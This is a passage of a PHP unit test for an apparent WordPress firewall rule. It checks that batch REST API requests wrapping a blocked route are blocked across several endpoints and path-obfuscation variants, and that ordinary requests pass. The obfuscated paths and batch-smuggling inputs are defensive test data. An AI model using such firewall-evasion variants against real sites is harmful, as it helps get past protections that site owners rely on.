        foreach (['/wp-json/batch/v1', '//wp-json/batch/v1/', '/?rest_route=/batch/v1', '/index.php?rest_route=%2Fbatch%2Fv1', '/wp-json/wc/store/v1/batch', '/wp-json/wc/store/batch'] as $uri) {
            foreach (['/foo/v1/x', '/foo/v1/x?b=1', '//host/foo/v1/x', 'https://host/FOO/v1/x', '/foo/%761/x'] as $path) {
                self::assertSame('block', $this->send($uri, [], (string) json_encode($batch($path)), 'application/json', $waf)['action'], $uri . ' ' . $path);
            }
            self::assertSame('block', $this->send($uri, [], (string) json_encode($batch('/foo/v1/x', 'delete')), 'application/json', $waf)['action'], $uri);
            self::assertSame('block', $this->send($uri, [], http_build_query($batch('/foo/v1/x')), self::FORM, $waf)['action'], $uri . ' form');
            self::assertSame('log', $this->send($uri, [], (string) json_encode($batch('/bar/v1/x')), 'application/json', $waf)['action'], $uri . ' other path');
            self::assertSame('log', $this->send($uri, [], (string) json_encode($batch('/foo/v1/x', 'PATCH')), 'application/json', $waf)['action'], $uri . ' other method');
            self::assertSame('log', $this->send($uri, [], (string) json_encode($batch('/foo/v1/x', 'DELETE', 'fine')), 'application/json', $waf)['action'], $uri . ' ordinary value');
        }
        // The same words in a request that is not a batch, and broken lists, change nothing.
        self::assertSame('log', $this->send('/wp-json/other/v1/save', [], (string) json_encode($batch('/foo/v1/x')), 'application/json', $waf)['action']);
        foreach (['{"requests":"x"}', '{"requests":[1,null,{"path":[1],"method":{}}]}', '[]', 'x'] as $body) {
            self::assertAllowed($this->send('/wp-json/batch/v1', [], $body, 'application/json'), $body);
        }
        self::assertAllowed($this->send('/wp-json/wc/store/v1/batch', [], (string) json_encode(['requests' => [['path' => '/wc/store/v1/cart/add-item', 'method' => 'POST', 'headers' => ['Nonce' => 'abc'], 'body' => ['id' => 5, 'quantity' => 1]]]]), 'application/json'), 'cart');
    }
}

/** php://input with a given content. */
final class WafEngineRawBodyStream
{
    /** @var string */
    public static $body = '';

    /** @var resource|null */
    public $context;

    /** @var int */
    private $position = 0;

    /** @param string|null $opened */
    public function stream_open(string $path, string $mode, int $options, &$opened): bool
    {
        return true;
    }

    public function stream_read(int $count): string
    {
        $part = (string) substr(self::$body, $this->position, $count);
        $this->position += strlen($part);

        return $part;
    }

    public function stream_eof(): bool
    {
        return $this->position >= strlen(self::$body);
    }

    /** @return array<string,int> */
    public function stream_stat(): array
    {
        return [];
    }

    public function stream_seek(int $offset, int $whence): bool
    {
        $this->position = $offset;

        return true;
    }

    public function stream_tell(): int
    {
        return $this->position;
    }

    public function stream_set_option(int $option, int $first, ?int $second): bool
    {
        return false;
    }
}
